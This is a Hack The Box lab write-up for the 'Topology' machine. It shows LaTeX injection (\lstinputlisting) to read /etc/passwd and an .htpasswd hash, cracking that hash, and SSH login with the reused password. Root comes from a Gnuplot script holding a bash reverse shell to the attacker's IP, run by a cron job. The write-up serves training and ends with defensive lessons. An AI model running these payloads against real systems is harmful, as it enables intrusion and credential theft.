# **Hack The Box – Topology Write-up**

![](images/1.png)

**Platform:** Hack The Box  
**Machine:** Topology  
**Operating System:** Linux (Ubuntu)  
**Attacker IP:** `10.10.14.25`  
**Target IP:** `10.10.11.235`  
**Initial Access:** LaTeX Injection – Arbitrary File Read  
**User:** `vdaisley`  
**Privilege Escalation:** Abusing a root cron job running Gnuplot

_The attacker and target IP addresses used below are examples. Replace them with the addresses assigned to your current HTB VPN session and target machine._

## **1. Introduction**

Topology is a Linux machine that demonstrates how seemingly harmless web functionality can expose sensitive server files.

The initial enumeration revealed an HTTP service with a LaTeX equation generator hosted on a separate subdomain. By examining the application, I discovered that its LaTeX rendering functionality could be abused to read arbitrary files from the server.

This allowed me to retrieve credentials for a development subdomain. After cracking the password hash, I tested the credentials against SSH and obtained access as `vdaisley`.

During local enumeration, I discovered a scheduled task that executed Gnuplot as root and processed `.plt` files from a directory writable by regular users. By creating a malicious Gnuplot script, I was able to obtain a root shell.

## **2. Reconnaissance**

### **2.1 Full TCP Port Scan**

I began with a full TCP scan to identify which ports were accessible on the target.

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Topology]
└─$ nmap -Pn -p- 10.10.11.235
```

The scan revealed two open ports:

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

Only SSH and HTTP were exposed, so I focused the next scan on identifying the services and their versions.

### **2.2 Service Enumeration**

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Topology]
└─$ nmap -sV -sC -Pn -p 22,80 10.10.11.235
```

Relevant output:

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.7
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))

|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Miskatonic University | Topology Group
```

The target was running Ubuntu with Apache on port 80 and OpenSSH on port 22.

## **3. Web Enumeration**

I opened the website in a browser and inspected the landing page. It presented a university-themed website with information about the Topology Group.

Instead of relying only on the visible page, I inspected its HTML source code.

One interesting reference appeared in the source:

```
<a href="http://latex.topology.htb/equation.php">
    LaTeX Equation Generator
</a>
```

This revealed another subdomain:

```
latex.topology.htb
```

The link suggested that the application accepted LaTeX input and converted equations into PNG images.

I added the relevant hostnames to my local hosts file:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Topology]
└─$ sudo nano /etc/hosts
```

I added:

```
10.10.11.235 topology.htb
10.10.11.235 latex.topology.htb
```

After visiting the LaTeX subdomain, I found an equation-rendering interface.

## **4. Exploiting LaTeX Injection**

LaTeX renderers can become dangerous when user-controlled input is passed directly to the rendering engine without proper restrictions.

Some LaTeX commands allow files to be included in the generated document. If the application does not restrict these commands, an attacker may be able to read files from the server.

I tested this functionality with the following input:

```
$\lstinputlisting{/etc/passwd}$
```

The application rendered the requested file's contents in the generated output.

Arbitrary file read confirmed

This was a significant breakthrough because it meant I could potentially retrieve configuration files, credentials, and other sensitive information from the server.

## **5. Subdomain Enumeration**

Next, I searched for additional virtual hosts using FFUF.

I used a common subdomain wordlist and supplied the `Host` header dynamically.

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Topology]
└─$ ffuf -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ \
-u http://topology.htb/ \
-H 'Host: FUZZ.topology.htb' \
-fs 6767
```

The scan identified two interesting subdomains:

```
stats    [Status: 200, Size: 108]
dev      [Status: 401, Size: 463]
```

### **5.1 Stats Subdomain**

The `stats` subdomain displayed basic server statistics. It did not immediately provide an obvious way to gain access, so I moved on to the other discovery.

### **5.2 Development Subdomain**

The `dev` subdomain returned:

```
401 Unauthorized
```

This indicated that the service was protected by HTTP Basic Authentication.

I needed valid credentials to access it.

## **6. Retrieving the Basic Authentication Credentials**

Apache commonly uses `.htpasswd` files to store credentials for Basic Authentication.

A typical location for a virtual host's password file might be:

```
/var/www/dev/.htpasswd
```

Since I had already confirmed arbitrary file read through the LaTeX renderer, I tried retrieving this file.

I submitted the following LaTeX input:

```
$\lstinputlisting{/var/www/dev/.htpasswd}$
```

The rendered output revealed an Apache password hash:

```
vdaisley:$apr1$1ONUB/S2$58eeNVirnRDB5zAIbIxTY0
```

I now had a username and a password hash.

## **7. Cracking the Password Hash**

Before attempting to crack the hash, I identified its format using Name-That-Hash.

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Topology]
└─$ nth --text '$apr1$1ONUB/S2$58eeNVirnRDB5zAIbIxTY0'
```

The result identified the hash as Apache MD5 (`$apr1$`), also known as MD5-APR1.

I saved the hash into a file:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Topology]
└─$ nano hash.txt
```

Then I used John the Ripper with the RockYou wordlist:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Topology]
└─$ john hash.txt --wordlist=/usr/share/SecLists/Passwords/Leaked-Databases/rockyou.txt
```

John successfully recovered the password:

```
calculus20
```

The credentials were now:

```
Username: vdaisley
Password: calculus20
```

## **8. Testing Credential Reuse**

The development website used Basic Authentication, but I also wanted to check whether the same credentials were valid for SSH.

I attempted to connect to the target:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Topology]
└─$ ssh vdaisley@10.10.11.235
```

After entering the recovered password, the connection succeeded.

```
Welcome to Ubuntu 20.04.6 LTS

vdaisley@topology:~$
```

I checked the account's identity and group memberships:

```
vdaisley@topology:~$ id
```

Output:

```
uid=1007(vdaisley) gid=1007(vdaisley) groups=1007(vdaisley)
```

Initial access obtained

I now had a shell on the target as `vdaisley`.

## **9. Local Enumeration**

After obtaining access, I started looking for possible privilege escalation opportunities.

I wanted to identify scheduled tasks, unusual processes, and services running with elevated privileges.

For this, I used **pspy**, a tool that monitors processes without requiring root privileges.

I transferred the binary to the target and executed it:

```
vdaisley@topology:~$ cd /tmp

vdaisley@topology:/tmp$ ./pspy64
```

Among the process events, I noticed something interesting:

```
2023/07/09 09:17:01 CMD: UID=0 PID=2456 |
/bin/sh -c find "/opt/gnuplot" -name "*.plt" -exec gnuplot {} \;

2023/07/09 09:17:01 CMD: UID=0 PID=2457 |
find /opt/gnuplot -name *.plt -exec gnuplot {} ;

2023/07/09 09:17:01 CMD: UID=0 PID=2470 |
gnuplot /opt/gnuplot/networkplot.plt
```

These entries revealed that a scheduled task was executing Gnuplot as the root user.

More importantly, the task searched the following directory:

```
/opt/gnuplot
```

It then executed every file ending in `.plt`.

This suggested a possible privilege escalation path. If a regular user could write a `.plt` file into this directory, the root-owned scheduled task might execute it.

## **10. Exploiting Gnuplot for Root Access**

I checked the permissions of the `/opt` directory and its contents.

```
vdaisley@topology:~$ ls -la /opt
```

The output showed:

```
total 12
drwxr-xr-x  3 root root 4096 May 19 13:04 .
drwxr-xr-x 18 root root 4096 Jun 12 10:37 ..
drwx-wx-wx  2 root root 4096 Jun 14 07:45 gnuplot
```

The important detail was the permissions on the `gnuplot` directory:

```
drwx-wx-wx
```

The directory allowed users to create files even though it was owned by root.

Since the scheduled task executed `.plt` files from this location as root, I could create a Gnuplot script containing a system command.

### **10.1 Creating a Malicious Gnuplot Script**

First, I created a file inside the directory:

```
vdaisley@topology:~$ touch /opt/gnuplot/shell.plt
```

I then added a command to establish a reverse shell connection.

```
system "bash -c 'bash -i >& /dev/tcp/10.10.14.25/9001 0>&1'"
```

The attacker IP in the command points to my HTB VPN interface.

### **10.2 Starting the Listener**

Before the scheduled task processed the new file, I opened a Netcat listener on my attacker machine:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Topology]
└─$ nc -lvnp 9001
```

### **10.3 Waiting for the Scheduled Task**

The cron job periodically searched `/opt/gnuplot` for `.plt` files and executed them using Gnuplot.

When it processed my newly created script, the system command was executed with root privileges.

The reverse connection arrived at my listener:

```
Listening on 0.0.0.0 9001
Connection received on 10.10.11.235 40352
```

I checked the current user:

```
root@topology:~# id
```

Output:

```
uid=0(root) gid=0(root) groups=0(root)
```

Root access obtained

The privilege escalation was successful.

![](images/2.png)

## **11. Attack Path Summary**

1. **Port scanning**
    
    Discovered SSH (22) and HTTP (80).
    
2. **Web source inspection**
    
    Found the `latex.topology.htb` subdomain.
    
3. **LaTeX Injection**
    
    Used `\lstinputlisting` to read `/etc/passwd` and other files.
    
4. **Subdomain discovery**
    
    Found the protected `dev` subdomain.
    
5. **Credential extraction**
    
    Retrieved `.htpasswd` and cracked the Apache MD5 hash.
    
6. **Initial shell**
    
    Reused the password to SSH as `vdaisley`.
    
7. **Privilege escalation discovery**
    
    Found a root cron job executing `.plt` files using Gnuplot.
    
8. **Root shell**
    
    Created a malicious Gnuplot script and received a root reverse shell.
    

## **12. Important Security Lessons**

1. **Validate LaTeX input:** Applications that render user-provided LaTeX should restrict dangerous commands and isolate the rendering process.
    
2. **Protect sensitive files:** Configuration files such as `.htpasswd` should not be readable through an application feature.
    
3. **Avoid password reuse:** A password intended for website authentication should not also provide SSH access.
    
4. **Review cron jobs:** Scheduled tasks running as root must not execute files that ordinary users can create or modify.
    
5. **Use safe directory permissions:** Writable directories should not contain scripts that are automatically executed with elevated privileges.
    
6. **Monitor privileged processes:** Tools such as pspy can help identify scheduled jobs and processes that are otherwise difficult to notice.
